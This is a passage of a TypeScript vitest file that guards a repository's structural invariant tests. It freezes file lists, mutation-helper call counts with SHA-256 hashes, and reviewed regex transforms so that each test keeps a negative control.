// META-invariant: the exact, reviewed set of structural-oracle tests must keep
// executable NEGATIVE-control coverage.
//
// CLAUDE.md rule since v3.6.4: an invariant test that always passes proves
// nothing. This guard therefore enforces both parts of the contract:
//   (a) exact membership of the 26 convention-named invariant files plus the
//       10 curated structural files whose historical names do not match it;
//   (b) one direct `it`/`test`/`describe` registration with a NEGATIVE title
//       and an assertion that is not obviously unreachable, or a reviewed
//       header exemption comment.
//
// Registration is deliberately fail-closed: only direct top-level calls and
// direct calls inside direct `describe` callbacks count. Aliases, `.each`,
// `.skip`, `.todo`, and other registration wrappers are unsupported. An
// unconditional runtime skip through the current test-context parameter ends
// that assertion path; a conditional environment guard may leave a later CI
// assertion reachable. Assertion recognition is syntactic, not a proof that an
// assertion is discriminating; for example, this guard cannot distinguish a
// useful matcher from a tautology. It also does not resolve whether
// `expect`/`assert` identifiers are shadowed.

import { createHash } from "node:crypto";
import { promises as fs } from "node:fs";
import * as path from "node:path";
import ts from "typescript";
import { beforeAll, describe, expect, it } from "vitest";
import { replaceAllExactly, replaceExactly, replaceIntegerAllExactly } from "./helpers/exact-source-mutation.js";
import {
  createReleaseMutationIdentityAuditor,
  observeReleaseMutationTransitionMatrix,
  releaseMutationIdentityAuditProblems
} from "./release-mutation-identity-audit.js";
import { releaseMutationVersionedTransitionAuditProblems } from "./release-mutation-transition-audit.js";

const repoRoot = path.resolve(__dirname, "..");
const RELEASE_MUTATION_IDENTITY_FIXTURE_SHA256 = "8205d24e6d42dd4cb8986368611514131abe701434beb30150e33ea08f4b1288";
const RELEASE_MUTATION_TRANSITION_FIXTURE_SHA256 = "81300288304b229c04a77861cc9cc052cc713ae2df6f3080cfe7e2020698150d";
const releaseMutationIdentityFixturePath = path.join(repoRoot, "tests/fixtures/release-mutation-identity.v2.json");
const releaseMutationTransitionFixturePath = path.join(repoRoot, "tests/fixtures/release-mutation-transition.v3.json");
const releaseIntegritySourcePath = path.join(repoRoot, "tests/release-integrity.test.ts");

interface MutableIdentityControlManifest {
  readonly cases: Array<{
    readonly checks: Array<{
      readonly expectation: { regex?: string };
      readonly invoke: {
        readonly inputs: {
          readonly arguments: Array<{ readonly id?: string; readonly kind: string; readonly slot: string }>;
          callee: string;
        };
        kind: string;
      };
    }>;
  }>;
  readonly mutations: Array<{
    readonly id: string;
    readonly expressions: {
      readonly needle: { raw: string; resolved: string };
      readonly source: { resolved: string };
    };
    replacementDependency: string | null;
  }>;
  readonly sources: Array<{
    contentSha256: string;
    readonly declarativeBinding: string;
    readonly id: string;
    readonly legacyExpressions: string[];
    readonly order: number;
    readonly origin: unknown;
    semanticFingerprint: string;
  }>;
}

type MutableIdentityControlCheck = MutableIdentityControlManifest["cases"][number]["checks"][number];

function identityControlCheck(manifest: MutableIdentityControlManifest, kind: string): MutableIdentityControlCheck {
  const check = manifest.cases
    .flatMap((identityCase) => identityCase.checks)
    .find((entry) => entry.invoke.kind === kind);
  if (check === undefined) throw new Error(`release identity fixture has no ${kind} invocation`);
  return check;
}

function sha256Text(value: string): string {
  return createHash("sha256").update(value).digest("hex");
}

function diagnosticMultisetDifference(candidate: readonly string[], baseline: readonly string[]): string[] {
  const remainingBaseline = new Map<string, number>();
  for (const problem of baseline) {
    remainingBaseline.set(problem, (remainingBaseline.get(problem) ?? 0) + 1);
  }
  return candidate.filter((problem) => {
    const remaining = remainingBaseline.get(problem) ?? 0;
    if (remaining === 0) return true;
    remainingBaseline.set(problem, remaining - 1);
    return false;
  });
}

function firstIdentityEntry<T>(values: readonly T[], label: string): T {
  const value = values[0];
  if (value === undefined) throw new Error(`release identity fixture has no ${label}`);
  return value;
}

// Freeze the convention-named side too: a one-for-one delete/add swap must not
// evade review merely because the aggregate count remains unchanged.
const EXPECTED_NAMED_STRUCTURAL_FILES = [
  "abs-path-leak-invariant.test.ts",
  "cache-isolation-invariant.test.ts",
  "cli-flag-docs-invariant.test.ts",
  // Added 2026-10-15 after the residue audit: seven lines of unresolved-merge
  // residue reached main with every gate green, because no gate scanned tracked
  // text for it. The sweep is structural (it reads every tracked file) and its
  // two negative controls are inside the file, so it belongs under this census.
  "conflict-residue-invariant.test.ts",
  "docker-glama-invariant.test.ts",
  "enforcement-guard-invariant.test.ts",
  "entrypoint-guard-invariant.test.ts",
  "erasure-invariant.test.ts",
  "fence-toggle-invariant.test.ts",
  "github-metadata-invariant.test.ts",
  "k1-ast-invariant.test.ts",
  "k1-class-invariant.test.ts",
  "k3-readonly-hint-invariant.test.ts",
  "module-header-claim-invariant.test.ts",
  "name-fold-invariant.test.ts",
  "no-graymatter-invariant.test.ts",
  "optional-dep-leak-invariant.test.ts",
  "parser-desync-invariant.test.ts",
  "parser-input-cap-invariant.test.ts",
  "phantom-import-invariant.test.ts",
  "readme-anchor-invariant.test.ts",
  "resource-bound-invariant.test.ts",
  "scope-completeness-invariant.test.ts",
  "sink-parity-invariant.test.ts",
  "smoke-default-vault-invariant.test.ts",
  "workflow-privilege-invariant.test.ts",
  "write-lifecycle-invariant.test.ts"
] as const;

// Historical structural tests that do not use the `*-invariant.test.ts` suffix
// are curated explicitly so they cannot dodge the same coverage rule.
const EXTRA_STRUCTURAL_FILES = [
  "docs-consistency.test.ts",
  "cli-parity.test.ts",
  "lint.test.ts",
  "no-internal-imports.test.ts",
  "meta-invariant-coverage.test.ts",
  "mcp-schema-compat.test.ts",
  // release-integrity is a structural oracle despite its historical filename.
  // Its mutation controls belong under the same fail-closed meta-guard.
  "release-integrity.test.ts",
  // The versioned release-mutation authority is structural despite its
  // historical filename and must share both NEGATIVE-control and raw-mutation
  // coverage with the invariant-suffixed files.
  "release-mutation-transition.test.ts",
  // v3.9.0-rc.26 (rc.25-audit LOW-1) — two more invariant-SHAPED tests that
  // assert source/state against a canonical value but aren't named
  // `*-invariant.test.ts`, so they escaped the glob. Both already carry a real
  // NEGATIVE control (k1-version-stamp drives `scanK1Stamps` on a bad fixture;
  // jsonld has an empty-answer control) — listing them keeps the meta-invariant
  // watching that those controls don't rot.
  "k1-version-stamp-consistency.test.ts",
  "jsonld.test.ts"
] as const;
const EXPECTED_STRUCTURAL_FILES = [...EXPECTED_NAMED_STRUCTURAL_FILES, ...EXTRA_STRUCTURAL_FILES] as const;
const EXPECTED_STRUCTURAL_FILE_COUNT = EXPECTED_STRUCTURAL_FILES.length;

// Source-reader candidates outside the structural census are derived from
// executable structure rather than another naming convention: direct/path-
// resolved authentic node:fs reads enter, and a conservative same-file rooted
// `src` enumeration + authentic read co-occurrence covers loop-carried paths.
// This is deliberately a fail-closed superset, not a claim that every member's
// every read targets production. Freeze it so classifier drift or a new reader
// cannot silently change the raw-mutation inventory.
const EXPECTED_SOURCE_READER_CANDIDATE_FILES = [
  "cli.test.ts",
  "crlf-heading.test.ts",
  "embed-db.test.ts",
  "embed-persistence-coordination.test.ts",
  "embeddings-offline.test.ts",
  "feedback.test.ts",
  "fold-offset.test.ts",
  "frontmatter.test.ts",
  "fts-persistence-coordination.test.ts",
  "fts5.test.ts",
  "hnsw-sync-critical-section.test.ts",
  "http-transport.test.ts",
  "line-terminator.test.ts",
  "ocr-admission.test.ts",
  "pages.test.ts",
  "parser-linear-budget.test.ts",
  "peek-meta.test.ts",
  "prepare-deps-failfast.test.ts",
  "redos-trailing-strip.test.ts",
  "release-mutation-identity-audit.ts",
  "resource-list-admission.test.ts",
  "tool-input-admission.test.ts",
  "watcher-startup-order.test.ts",
  "wikilink-scan.test.ts"
] as const;
const EXPECTED_SOURCE_READER_CANDIDATE_MEMBERSHIP_SHA256 =
  "24f188eef46e26a440a1751f5b6cea3575a2c2473097bd1cf1c7872add4c87d0";

// The raw-mutation inventory is the union of convention/curated structural
// tests and the independently derived source-reader candidate class. The shared helper
// is included separately so its implementation cannot quietly regress to the
// primitive it replaces.
const RAW_REPLACE_INVENTORY_FILES = [
  ...new Set([
    ...EXPECTED_STRUCTURAL_FILES,
    ...EXPECTED_SOURCE_READER_CANDIDATE_FILES,
    "helpers/exact-source-mutation.ts"
  ])
] as const;

interface ExactMutationHelperCallIdentity {
  readonly helper: "replaceExactly" | "replaceAllExactly" | "replaceIntegerAllExactly";
  readonly label: string;
  readonly needle: string;
  readonly replacement: string;
  readonly sourceIdentifier: string;
}

// AH-3 adds two fail-closed mutations around the shared write core. Keep their
// exact call identities beside the census so an unrelated helper call cannot
// compensate for deleting either delegate control while preserving the total.
const ABS_PATH_SHARED_WRITE_DELEGATE_MUTATIONS = [
  {
    helper: "replaceExactly",
    label: "writeNote shared-write-core delegate",
    needle: "return this.writeNoteContent(relPath, content, { overwrite: opts.overwrite });",
    replacement: "return this.writeNoteContent(relPath, content, opts);",
    sourceIdentifier: "realVault"
  },
  {
    helper: "replaceExactly",
    label: "binary rollback conditional-overwrite delegate",
    needle: "return this.writeNoteContent(relPath, content, { overwrite: opts.exclusive !== true });",
    replacement: "return this.writeNoteContent(relPath, content, { overwrite: false });",
    sourceIdentifier: "realVault"
  }
] as const satisfies readonly ExactMutationHelperCallIdentity[];

// These three controls used raw String.replace before the repository oracle
// was widened. Pin their exact helper identities so a same-count unrelated
// helper call cannot hide removal of the converted negative control.
const DOCS_CONSISTENCY_CONVERTED_RAW_MUTATIONS = [
  {
    helper: "replaceExactly",
    label: "coverage artifact action pin mutation",
    needle: "actions/download-artifact@3e5f45b2cfb9172054b4087a40e8e0b5a5461e7c",
    replacement: "actions/download-artifact@v8",
    sourceIdentifier: "downloadBlock"
  },
  {
    helper: "replaceExactly",
    label: "required CI inventory row mutation",
    needle: "2. `docker`",
    replacement: "2. `smoke`",
    sourceIdentifier: "exactInventory"
  },
  {
    helper: "replaceExactly",
    label: "unprotected CI inventory mutation",
    needle: "- `test-macos` is advisory.",
    replacement: "- `docker` is not branch-protected.",
    sourceIdentifier: "exactInventory"
  }
] as const satisfies readonly ExactMutationHelperCallIdentity[];

interface ExpectedMutationHelperCallCensus {
  readonly count: number;
  readonly sha256: string;
}

const EXPECTED_REPOSITORY_MUTATION_HELPER_CALL_ENTRIES = [
  // Seven pre-AH-3 controls plus the two exact shared-write delegate controls above.
  [
    "abs-path-leak-invariant.test.ts",
    {
      count: 7 + ABS_PATH_SHARED_WRITE_DELEGATE_MUTATIONS.length,
      sha256: "2f940a90290da0e5bb8a35f99e1038fd0f9a1cd601ae8db3192b38a492b8a6f9"
    }
  ],
  ["cli-parity.test.ts", { count: 6, sha256: "5b349c27f85149d25d497e65ba9d40319cde20ceb1bb81f349cecbaf4d27b90b" }],
  [
    "docker-glama-invariant.test.ts",
    { count: 1, sha256: "0b346e4ff26d80abbdfdddb580d782713cfd7edc1ab452c8abdb6fdbc1682ff1" }
  ],
  [
    "docs-consistency.test.ts",
    { count: 60, sha256: "3f7a1dd3e2771d4df066adb25e54dd9bcf98dd8ae305844c007077260e87d174" }
  ],
  [
    "enforcement-guard-invariant.test.ts",
    { count: 41, sha256: "2237d495a67d4f464327b5a576e71610705586c42ca45778e91c7dbb19e0bb0c" }
  ],
  [
    "erasure-invariant.test.ts",
    { count: 105, sha256: "ad6f743d9c99231d7895ad1fae9c71b20450d8e71bdd5164caab08b86b10d9a2" }
  ],
  [
    "embeddings-offline.test.ts",
    { count: 12, sha256: "bde7427c997bb94536aeed12784aec8ba5fc5a34db373e7f3c9e34303041e25b" }
  ],
  [
    "embed-persistence-coordination.test.ts",
    { count: 2, sha256: "0b0831620a47264e3bd14af455336c2cb2a2cd24871f8447993f7d4b4a4e8ae2" }
  ],
  [
    "fts-persistence-coordination.test.ts",
    { count: 1, sha256: "713c5e208f8b73dbe4423916973e77f95b6de5ecdf50ddf6ddd4d3778925c71d" }
  ],
  ["fts5.test.ts", { count: 5, sha256: "fd60ddb5cfe3f0081948e749c5aadb53374d09b44bebf5c3b24ed573ee0e040c" }],
  ["http-transport.test.ts", { count: 1, sha256: "4a199f3e843d763b7dcd9c1ea40088b3d91ca045b7c7ef6b44cec38fda3cbe5c" }],
  [
    "hnsw-sync-critical-section.test.ts",
    { count: 6, sha256: "c8d9ddbc97806bdbf377279de1c49f62d801a5b1e7969ff98a56beb6878f8103" }
  ],
  [
    "k1-ast-invariant.test.ts",
    { count: 4, sha256: "158ed47c7658f2eaf0315efac7625c9e7bd7781235717bb395db0a75c5115353" }
  ],
  [
    "k1-class-invariant.test.ts",
    { count: 102, sha256: "07ecdcd22c8c3af935e14623d446bc5c94d5da161b976e89602ebbeb28aafbb5" }
  ],
  ["jsonld.test.ts", { count: 11, sha256: "6f69b9f74c7d3aeabb217046d01bd74b2936ff673f828012a233ed93f0f83513" }],
  [
    "meta-invariant-coverage.test.ts",
    { count: 57, sha256: "76de0dc8d650a788aba10287eee36c7d054fbc5c2a48a4c66137087748eb52de" }
  ],
  [
    "no-internal-imports.test.ts",
    { count: 79, sha256: "1fbe3e5b9771c5b7833180a7fa839286a2834bbb4f4bc3c997a4ee225a8df823" }
  ],
  ["ocr-admission.test.ts", { count: 2, sha256: "90087510a75587d7bc1e3f94812692b128d5466f4aba05638305fa2815809faa" }],
  ["pages.test.ts", { count: 53, sha256: "de35eafef7713a01bbac0b16a6b212a1c9216a047969ab4c010fc913fcbe2f47" }],
  [
    "prepare-deps-failfast.test.ts",
    { count: 1, sha256: "2a19343d6f9170babadb5554d0ec29a0dc115e05a00f71bf50216a3361b4328a" }
  ],
  [
    "release-mutation-transition.test.ts",
    { count: 10, sha256: "0071e2afc83f41f3a8080732e7432e0daad5c2097cde8bb7e149e69934ce87ab" }
  ],
  [
    "resource-bound-invariant.test.ts",
    { count: 1, sha256: "f722041ac7a71d89cc6982ff9eef750910c78348f5f3f2d7e30aff8125926ffe" }
  ],
  [
    "resource-list-admission.test.ts",
    { count: 3, sha256: "7415071098c193d717e9e19905ad29617a3bd50a243803bf37f029380e039cc2" }
  ],
  [
    "sink-parity-invariant.test.ts",
    { count: 1, sha256: "e6dd6ac19c0ac0eb7d7a02fa69728040c0776ba19d1d9cb7857d62c8bff0825c" }
  ],
  [
    "smoke-default-vault-invariant.test.ts",
    { count: 1, sha256: "dbfe6230ed7c3b927ae2e218dc05529d0f04931bd3d247b09b10a755da98753f" }
  ],
  [
    "tool-input-admission.test.ts",
    { count: 1, sha256: "2e71bb8b1cddaad1f217d2f56689bc1a392f23e07cb1d9653bd464bcdb34b855" }
  ],
  [
    "watcher-startup-order.test.ts",
    { count: 44, sha256: "65f8cee2e6cb825d1911c9fddea5447fefac3e2dc8fffa6eee39d31d49f1a6b0" }
  ],
  [
    "write-lifecycle-invariant.test.ts",
    { count: 20, sha256: "4acb29da9bd54ff345e5eae9c1d352303a557a40d90138595b00785771b547db" }
  ]
] as const satisfies readonly (readonly [string, ExpectedMutationHelperCallCensus])[];
const EXPECTED_REPOSITORY_MUTATION_HELPER_CALLS = new Map<string, ExpectedMutationHelperCallCensus>(
  EXPECTED_REPOSITORY_MUTATION_HELPER_CALL_ENTRIES
);
const EXPECTED_REPOSITORY_MUTATION_HELPER_IMPORT_ENTRIES = [
  ["abs-path-leak-invariant.test.ts", ["replaceExactly"]],
  ["cli-parity.test.ts", ["replaceExactly"]],
  ["docker-glama-invariant.test.ts", ["replaceExactly"]],
  ["docs-consistency.test.ts", ["replaceAllExactly", "replaceExactly", "replaceIntegerAllExactly"]],
  ["embed-persistence-coordination.test.ts", ["replaceExactly"]],
  ["embeddings-offline.test.ts", ["replaceExactly"]],
  ["enforcement-guard-invariant.test.ts", ["replaceAllExactly", "replaceExactly"]],
  ["erasure-invariant.test.ts", ["replaceExactly"]],
  ["fts-persistence-coordination.test.ts", ["replaceExactly"]],
  ["fts5.test.ts", ["replaceExactly"]],
  ["hnsw-sync-critical-section.test.ts", ["replaceExactly"]],
  ["http-transport.test.ts", ["replaceExactly"]],
  ["jsonld.test.ts", ["replaceExactly"]],
  ["k1-ast-invariant.test.ts", ["replaceExactly"]],
  ["k1-class-invariant.test.ts", ["replaceAllExactly", "replaceExactly"]],
  ["meta-invariant-coverage.test.ts", ["replaceAllExactly", "replaceExactly", "replaceIntegerAllExactly"]],
  ["no-internal-imports.test.ts", ["replaceExactly"]],
  ["ocr-admission.test.ts", ["replaceExactly"]],
  ["pages.test.ts", ["replaceExactly"]],
  ["prepare-deps-failfast.test.ts", ["replaceExactly"]],
  ["release-mutation-transition.test.ts", ["replaceExactly"]],
  ["resource-bound-invariant.test.ts", ["replaceExactly"]],
  ["resource-list-admission.test.ts", ["replaceExactly"]],
  ["sink-parity-invariant.test.ts", ["replaceExactly"]],
  ["smoke-default-vault-invariant.test.ts", ["replaceExactly"]],
  ["tool-input-admission.test.ts", ["replaceExactly"]],
  ["watcher-startup-order.test.ts", ["replaceExactly"]],
  ["write-lifecycle-invariant.test.ts", ["replaceExactly"]]
] as const satisfies readonly (readonly [string, readonly string[]])[];
const EXPECTED_REPOSITORY_MUTATION_HELPER_IMPORTS = new Map<string, readonly string[]>(
  EXPECTED_REPOSITORY_MUTATION_HELPER_IMPORT_ENTRIES
);
const EXACT_MUTATION_HELPERS = new Set(["replaceExactly", "replaceAllExactly", "replaceIntegerAllExactly"]);
const EXACT_MUTATION_HELPER_IMPLEMENTATION_FILE = "helpers/exact-source-mutation.ts";
// release-integrity predates the shared helper and independently pins its two local
// definitions, every direct call, and alias/shadowing failures. Keep this exception
// exact instead of letting an open-ended "local helper" category bypass the census.
const LOCAL_EXACT_MUTATION_HELPER_AUTHORITY_ENTRIES = [
  ["release-integrity.test.ts", ["replaceAllExactly", "replaceExactly"]]
] as const satisfies readonly (readonly [string, readonly string[]])[];
const LOCAL_EXACT_MUTATION_HELPER_AUTHORITIES = new Map<string, readonly string[]>(
  LOCAL_EXACT_MUTATION_HELPER_AUTHORITY_ENTRIES
);

/** Report repeated tuple keys before Map construction can silently last-win. */
function duplicateStringEntryKeys(entries: readonly (readonly [string, unknown])[]): string[] {
  const seen = new Set<string>();
  const duplicates = new Set<string>();
  for (const [key] of entries) {
    if (seen.has(key)) duplicates.add(key);
    seen.add(key);
  }
  return [...duplicates].sort();
}

/** Report tuple keys that are not members of their authoritative source census. */
function entryKeysOutside(entries: readonly (readonly [string, unknown])[], allowed: ReadonlySet<string>): string[] {
  return entries
    .map(([key]) => key)
    .filter((key) => !allowed.has(key))
    .sort();
}

/** Require every reviewed ordinary transform to name the owner whose complete file is frozen. */
function ownerlessReviewedTransformIds(
  entries: readonly { readonly filename: string; readonly id: string; readonly owner?: string }[]
): string[] {
  return entries
    .filter((entry) => entry.owner === undefined)
    .map((entry) => entry.id)
    .sort();
}

/** Require a deliberate list edit for every structural-oracle addition, removal, or rename. */
function assertStructuralFileMembership(actual: ReadonlySet<string>): void {
  const expected = new Set<string>(EXPECTED_STRUCTURAL_FILES);
  const missing = EXPECTED_STRUCTURAL_FILES.filter((name) => !actual.has(name));
  const unexpected = [...actual].filter((name) => !expected.has(name)).sort();
  if (missing.length === 0 && unexpected.length === 0) return;

  const details: string[] = [];
  if (missing.length > 0) details.push(`missing: ${missing.join(", ")}`);
  if (unexpected.length > 0) details.push(`unexpected: ${unexpected.join(", ")}`);
  throw new Error(`structural invariant census mismatch (${details.join("; ")})`);
}

/** Unwrap syntax that cannot change the static identity of a property access. */
function unwrapStaticExpression(node: ts.Expression): ts.Expression {
  let current = node;
  while (
    ts.isParenthesizedExpression(current) ||
    ts.isAsExpression(current) ||
    ts.isTypeAssertionExpression(current) ||
    ts.isNonNullExpression(current) ||
    ts.isSatisfiesExpression(current)
  ) {
    current = current.expression;
  }
  return current;
}

/** Resolve only literal property spellings; dynamic properties remain unclassified. */
function staticPropertyText(node: ts.Node | undefined): string | null {
  let current = node;
  while (current) {
    if (ts.isComputedPropertyName(current)) current = current.expression;
    else if (
      ts.isParenthesizedExpression(current) ||
      ts.isAsExpression(current) ||
      ts.isTypeAssertionExpression(current) ||
      ts.isNonNullExpression(current) ||
      ts.isSatisfiesExpression(current)
    ) {
      current = current.expression;
    } else break;
  }
  if (current === undefined) return null;
  if (ts.isIdentifier(current) || ts.isStringLiteralLike(current)) return current.text;
  if (ts.isBinaryExpression(current) && current.operatorToken.kind === ts.SyntaxKind.PlusToken) {
    const left = staticStringExpressionText(current.left);
    const right = staticStringExpressionText(current.right);
    return left === null || right === null ? null : left + right;
  }
  return null;
}

/** Fold only literal string concatenation used as a computed property name. */
function staticStringExpressionText(node: ts.Expression): string | null {
  const current = unwrapStaticExpression(node);
  if (ts.isStringLiteralLike(current)) return current.text;
  if (ts.isBinaryExpression(current) && current.operatorToken.kind === ts.SyntaxKind.PlusToken) {
    const left = staticStringExpressionText(current.left);
    const right = staticStringExpressionText(current.right);
    return left === null || right === null ? null : left + right;
  }
  return null;
}

/** Type queries mention String APIs without creating an executable mutation sink. */
function isTypeOnlyAccess(node: ts.Node): boolean {
  let current: ts.Node | undefined = node.parent;
  while (current) {
    if (ts.isTypeQueryNode(current)) return true;
    current = current.parent;
  }
  return false;
}

/** True when an object-literal property belongs to the left side of an assignment pattern. */
function isDestructuringAssignmentProperty(node: ts.PropertyAssignment | ts.ShorthandPropertyAssignment): boolean {
  let current: ts.Node = node;
  while (current.parent) {
    const parent = current.parent;
    if (ts.isBinaryExpression(parent) && parent.operatorToken.kind === ts.SyntaxKind.EqualsToken) {
      return current.getStart() >= parent.left.getStart() && current.getEnd() <= parent.left.getEnd();
    }
    if (ts.isForOfStatement(parent) || ts.isForInStatement(parent)) {
      return current.getStart() >= parent.initializer.getStart() && current.getEnd() <= parent.initializer.getEnd();
    }
    if (ts.isStatement(parent) || ts.isFunctionLike(parent)) return false;
    current = parent;
  }
  return false;
}

const REVIEWED_ORDINARY_TRANSFORMS = [
  {
    binding: "normalizedQuotes",
    filename: "docs-consistency.test.ts",
    id: "pdf OCR quote normalization",
    method: "replace",
    owner: "function:normalize",
    pattern: "/[\"'`]/g",
    receiverRoot: "text",
    replacement: '""'
  },
  {
    binding: "normalizedWhitespace",
    filename: "docs-consistency.test.ts",
    id: "pdf OCR whitespace normalization",
    method: "replace",
    owner: "function:normalize",
    pattern: "/\\s+/g",
    receiverRoot: "normalizedQuotes",
    replacement: '" "'
  },
  {
    binding: "normalizedLifecycle",
    filename: "docs-consistency.test.ts",
    id: "lifecycle whitespace normalization",
    method: "replace",
    owner: "test:README, ROADMAP, and recipe prompt claims match the actual prompt contract",
    pattern: "/\\s+/g",
    receiverRoot: "lifecycle",
    replacement: '" "'
  },
  {
    binding: "unescapedGate",
    filename: "docs-consistency.test.ts",
    id: "release gate parenthesis unescape",
    method: "replace",
    owner: "function:requiredCiGates",
    pattern: "/\\\\([()])/g",
    receiverRoot: "gate",
    replacement: '"$1"'
  },
  {
    filename: "entrypoint-guard-invariant.test.ts",
    id: "entrypoint block-comment stripping",
    method: "replace",
    owner: "function:stripComments",
    pattern: String.raw`/\/\*[\s\S]*?\*\//g`,
    receiverRoot: "src",
    replacement: '""'
  },
  {
    filename: "entrypoint-guard-invariant.test.ts",
    id: "entrypoint line-comment stripping",
    method: "replace",
    owner: "function:stripComments",
    pattern: String.raw`/(^|[^:])\/\/[^\n]*/g`,
    receiverRoot: "src",
    replacement: '"$1"'
  },
  {
    filename: "docker-glama-invariant.test.ts",
    id: "release-check open-parenthesis unescape",
    method: "replaceAll",
    owner: "function:releasePlatformGateProblems",
    pattern: String.raw`"\\("`,
    receiverRoot: "name",
    replacement: '"("'
  },
  {
    filename: "docker-glama-invariant.test.ts",
    id: "release-check close-parenthesis unescape",
    method: "replaceAll",
    owner: "function:releasePlatformGateProblems",
    pattern: String.raw`"\\)"`,
    receiverRoot: "name",
    replacement: '")"'
  },
  {
    filename: "docker-glama-invariant.test.ts",
    id: "Docker COPY prefix stripping",
    method: "replace",
    owner: "function:analyzeDockerfile",
    pattern: String.raw`/^\s*COPY\s+/i`,
    receiverRoot: "line",
    replacement: '""'
  },
  {
    filename: "docker-glama-invariant.test.ts",
    id: "Docker local COPY dot-prefix stripping",
    method: "replace",
    owner: "function:analyzeDockerfile",
    pattern: String.raw`/^\.\//u`,
    receiverRoot: "source",
    replacement: '""'
  },
  {
    filename: "docker-glama-invariant.test.ts",
    id: "Docker local COPY slash-suffix stripping",
    method: "replace",
    owner: "function:analyzeDockerfile",
    pattern: String.raw`/\/$/u`,
    receiverRoot: "source",
    replacement: '""'
  },
  {
    filename: "fence-toggle-invariant.test.ts",
    id: "fence block-comment stripping",
    method: "replace",
    owner: "function:stripComments",
    pattern: String.raw`/\/\*[\s\S]*?\*\//g`,
    receiverRoot: "src",
    replacement: '""'
  },
  {
    filename: "fence-toggle-invariant.test.ts",
    id: "fence line-comment stripping",
    method: "replace",
    owner: "function:stripComments",
    pattern: String.raw`/\/\/[^\n]*/g`,
    receiverRoot: "src",
    replacement: '""'
  },
  {
    filename: "github-metadata-invariant.test.ts",
    id: "GitHub response CRLF normalization",
    method: "replace",
    owner: "function:parseIncludedResponse",
    pattern: String.raw`/\r\n/g`,
    receiverRoot: "stdout",
    replacement: '"\\n"'
  },
  {
    filename: "github-metadata-invariant.test.ts",
    id: "GitHub token-shape redaction",
    method: "replace",
    owner: "function:sanitizeGhDetail",
    pattern: String.raw`/\b(?:github_pat_[A-Za-z0-9_]+|gh[pousr]_[A-Za-z0-9_]+)\b/g`,
    receiverRoot: "detail",
    replacement: '"[REDACTED]"'
  },
  {
    filename: "github-metadata-invariant.test.ts",
    id: "GitHub environment-token redaction",
    method: "replace",
    owner: "function:sanitizeGhDetail",
    pattern: String.raw`/\b((?:GH|GITHUB)_TOKEN)\s*=\s*\S+/gi`,
    receiverRoot: "detail",
    replacement: '"$1=[REDACTED]"'
  },
  {
    filename: "github-metadata-invariant.test.ts",
    id: "GitHub authorization-header redaction",
    method: "replace",
    owner: "function:sanitizeGhDetail",
    pattern: String.raw`/\b(authorization:\s*(?:bearer|token))\s+\S+/gi`,
    receiverRoot: "detail",
    replacement: '"$1 [REDACTED]"'
  },
  {
    filename: "github-metadata-invariant.test.ts",
    id: "GitHub diagnostic whitespace compaction",
    method: "replace",
    owner: "function:sanitizeGhDetail",
    pattern: String.raw`/\s+/g`,
    receiverRoot: "detail",
    replacement: '" "'
  },
  {
    filename: "erasure-invariant.test.ts",
    id: "erasure source-path separator normalization",
    method: "replace",
    owner: "function:walk",
    pattern: String.raw`/\\/gu`,
    receiverRoot: "path",
    replacement: '"/"'
  },
  {
    filename: "erasure-invariant.test.ts",
    id: "SQLite positive-shape label normalization",
    method: "replaceAll",
    owner: "test:SQLite preflight admits a $shape family",
    pattern: "/[^a-z]+/gi",
    receiverRoot: "shape",
    replacement: '"-"'
  },
  {
    filename: "erasure-invariant.test.ts",
    id: "SQLite suffix label normalization",
    method: "replace",
    owner: "test:SQLite preflight rejects a $hazard $suffix leaf without changing it",
    pattern: '"-"',
    receiverRoot: "suffixLabel",
    replacement: '""'
  },
  {
    filename: "erasure-invariant.test.ts",
    id: "sensitive-reader kind label normalization",
    method: "replaceAll",
    owner: "test:sensitive reader enforces the $kind leaf contract",
    pattern: '" "',
    receiverRoot: "kind",
    replacement: '"-"'
  },
  {
    filename: "erasure-invariant.test.ts",
    id: "sensitive-reader growth label normalization",
    method: "replaceAll",
    owner: "test:sensitive reader bounds a generation that grows $growth",
    pattern: '" "',
    receiverRoot: "growth",
    replacement: '"-"'
  },
  {
    filename: "erasure-invariant.test.ts",
    id: "publisher kind label normalization",
    method: "replaceAll",
    owner: "test:publisher admits a $kind final leaf",
    pattern: '" "',
    receiverRoot: "kind",
    replacement: '"-"'
  },
  {
    filename: "erasure-invariant.test.ts",
    id: "hardlink route label normalization",
    method: "replaceAll",
    owner: "test:distinct folded hardlinks to one symlink cannot authorize the $route",
    pattern: '" "',
    receiverRoot: "route",
    replacement: '"-"'
  },
  {
    filename: "k1-class-invariant.test.ts",
    id: "K-1 statement semicolon normalization",
    method: "replace",
    owner: "function:isBoundRefusalCondition",
    pattern: "/;$/u",
    receiverRoot: "statement",
    replacement: '""'
  },
  {
    filename: "k1-class-invariant.test.ts",
    id: "K-1 block-comment stripping",
    method: "replace",
    owner: "function:withoutComments",
    pattern: String.raw`/\/\*[\s\S]*?\*\//g`,
    receiverRoot: "source",
    replacement: '""'
  },
  {
    filename: "k1-class-invariant.test.ts",
    id: "K-1 line-comment stripping",
    method: "replace",
    owner: "function:withoutComments",
    pattern: String.raw`/^\s*\/\/.*$/gm`,
    receiverRoot: "source",
    replacement: '""'
  },
  {
    filename: "k1-ast-invariant.test.ts",
    id: "K-1 module-extension normalization",
    method: "replace",
    owner: "function:isAuthorityModuleSpecifier",
    pattern: String.raw`/\.[cm]?[jt]s$/`,
    receiverRoot: "path",
    replacement: '""'
  },
  {
    filename: "k1-ast-invariant.test.ts",
    id: "K-1 source-path separator normalization",
    method: "replaceAll",
    owner: "function:isReviewedSafeClearOnlySite",
    pattern: String.raw`"\\"`,
    receiverRoot: "filePath",
    replacement: '"/"'
  },
  {
    filename: "line-terminator.test.ts",
    id: "line-terminator block-comment stripping",
    method: "replace",
    owner: "function:rawLineOpOffenders",
    pattern: String.raw`/\/\*[\s\S]*?\*\//g`,
    receiverRoot: "source",
    replacement: '""'
  },
  {
    filename: "line-terminator.test.ts",
    id: "line-terminator line-comment stripping",
    method: "replace",
    owner: "function:rawLineOpOffenders",
    pattern: String.raw`/\/\/.*$/`,
    receiverRoot: "l",
    replacement: '""'
  },
  {
    filename: "redos-trailing-strip.test.ts",
    id: "ReDoS source-path separator normalization",
    method: "replace",
    owner: "function:walk",
    pattern: String.raw`/\\/gu`,
    receiverRoot: "path",
    replacement: '"/"'
  },
  {
    filename: "redos-trailing-strip.test.ts",
    id: "ReDoS trailing-slash parity transform",
    method: "replace",
    owner: "test:stripTrailingSlashes is byte-identical to the old /\\/+$/ regex (POSITIVE — correctness parity)",
    pattern: String.raw`/\/+$/`,
    receiverRoot: "c",
